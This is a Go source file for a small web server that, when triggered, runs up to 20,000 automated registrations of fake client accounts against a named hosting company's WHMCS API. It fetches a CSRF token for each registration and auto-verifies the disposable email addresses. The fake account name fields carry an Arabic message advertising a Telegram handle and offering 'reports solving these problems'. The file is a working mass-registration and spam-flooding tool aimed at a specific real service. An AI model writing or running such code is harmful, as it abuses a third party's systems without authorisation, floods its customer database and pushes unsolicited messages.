package main

import (
	"bytes"
	"context"
	"encoding/json"
	"first/tmp_mail"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
)

const (
	baseURL       = "https://www.sohobcom.ye"
	csrfEndpoint  = baseURL + "/api/auth/csrf"
	endpointURL   = baseURL + "/api/whmcs/clients"
	totalRequests = 20000
)

type CSRFResponse struct {
	CSRFToken string `json:"csrfToken"`
}

type NewClientPayload struct {
	AccountType string `json:"accountType"`
	Address1    string `json:"address1"`
	Address2    string `json:"address2"`
	City        string `json:"city"`
	Country     string `json:"country"`
	Currency    string `json:"currency"`
	Email       string `json:"email"`
	Firstname   string `json:"firstname"`
	Lang        string `json:"lang"`
	Lastname    string `json:"lastname"`
	Password    string `json:"password"`
	Phonenumber string `json:"phonenumber"`
	Postcode    string `json:"postcode"`
	Secondname  string `json:"secondname"`
	State       string `json:"state"`
	Thirdname   string `json:"thirdname"`
}

type RequestResult struct {
	Address string
	Status  int
	Body    string
	Err     error
}

func fetchCSRFToken(client *http.Client) (string, error) {
	req, err := http.NewRequest(http.MethodGet, csrfEndpoint, nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("Accept", "application/json")

	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return "", fmt.Errorf("unexpected csrf status: %d", resp.StatusCode)
	}

	for _, c := range resp.Cookies() {
		if c.Name == "client_csrf" && c.Value != "" {
			return c.Value, nil
		}
	}

	var csrfResp CSRFResponse
	if err := json.NewDecoder(resp.Body).Decode(&csrfResp); err != nil {
		return "", err
	}
	if csrfResp.CSRFToken == "" {
		return "", fmt.Errorf("empty csrfToken in response")
	}

	return csrfResp.CSRFToken, nil
}

func sendRequest(client *http.Client, address string, csrfToken string, payload []byte) RequestResult {
	req, err := http.NewRequest(http.MethodPost, endpointURL, bytes.NewReader(payload))
	if err != nil {
		return RequestResult{Address: address, Err: err}
	}

	req.Header.Set("Accept", "application/json")
	req.Header.Set("Content-Type", "application/json")
	req.AddCookie(&http.Cookie{Name: "client_csrf", Value: csrfToken})

	resp, err := client.Do(req)
	if err != nil {
		return RequestResult{Address: address, Err: err}
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return RequestResult{
			Address: address,
			Status:  resp.StatusCode,
			Err:     err,
		}
	}

	return RequestResult{
		Address: address,
		Status:  resp.StatusCode,
		Body:    strings.TrimSpace(string(body)),
	}
}

func logResult(logger *slog.Logger, result RequestResult) {
	if result.Err != nil {
		logger.Error(
			"request failed",
			"request", result.Address,
			"status", result.Status,
			"reason", result.Err.Error(),
		)
		return
	}

	reason := result.Body
	if reason == "" {
		reason = http.StatusText(result.Status)
	}

	if result.Status >= 200 && result.Status < 300 {
		logger.Info(
			"request succeeded",
			"request", result.Address,
			"status", result.Status,
			"reason", reason,
		)
		return
	}

	logger.Error(
		"request failed",
		"request", result.Address,
		"status", result.Status,
		"reason", reason,
	)
}

func run() {
	file, _ := os.OpenFile("log.txt", os.O_CREATE|os.O_RDWR|os.O_APPEND, 0777)
	multiIO := io.MultiWriter(os.Stdout, file)

	log := slog.New(slog.NewTextHandler(multiIO, nil))

	client := &http.Client{
		Timeout: 20 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	for i := 3; i <= totalRequests; i++ {
		address := tmp_mail.RandomString()
		csrfToken, err := fetchCSRFToken(client)
		if err != nil {
			log.Error("failed to fetch csrf token", "request", address, "reason", err.Error())
			continue
		}

		body, err := payload(address)
		if err != nil {
			log.Error("failed to marshal request payload", "request", address, "reason", err.Error())
			continue
		}

		result := sendRequest(client, address, csrfToken, body)
		verifyUrl, err := tmp_mail.VerifyEmail(address)
		if err != nil {
			log.Error(
				"request failed",
				"request", result.Address,
				"status", 400,
				"reason", err.Error(),
			)
			continue
		}
		status, body, err := VerifyEmail(context.Background(), client, verifyUrl, csrfToken)
		if err != nil {
			log.Error(
				"request failed",
				"request", result.Address,
				"status", status,
				"reason", err.Error(),
			)
			continue
		}
		logResult(log, result)
	}
}

func payload(mail string) ([]byte, error) {
	return json.Marshal(NewClientPayload{
		AccountType: "individual",
		Address1:    "N/A",
		Address2:    "",
		City:        "N/A",
		Country:     "YE",
		Currency:    "USD",
		Email:       mail,
		Firstname:   "للتواصل معي على تلجرام @CobraaSupport",
		Lang:        "ar",
		Lastname:    "ولو في فرصة للتوظيف جاهز",
		Password:    "2ZVupiH)xxcC+n3",
		Phonenumber: "0000000000",
		Postcode:    "00000",
		Secondname:  "أو بزودكم بتقارير حل هذه المشاكل",
		State:       "N/A",
		Thirdname:   "",
	})
}

func startA(ctx *gin.Context) {
	go run()
	ctx.JSON(200, gin.H{
		"mesaage": "s",
	})
}

func getLogs(ctx *gin.Context) {
	data, err := os.ReadFile("log.txt")
	if err != nil {
		ctx.JSON(500, gin.H{
			"ERR": err.Error(),
		})
		return
	}

	ctx.Data(200, "text/plain; charset=utf-8", data)
}

func main() {
	app := gin.Default()
	app.GET("/", startA)
	app.GET("/log", getLogs)
	app.Run(":8080")

}
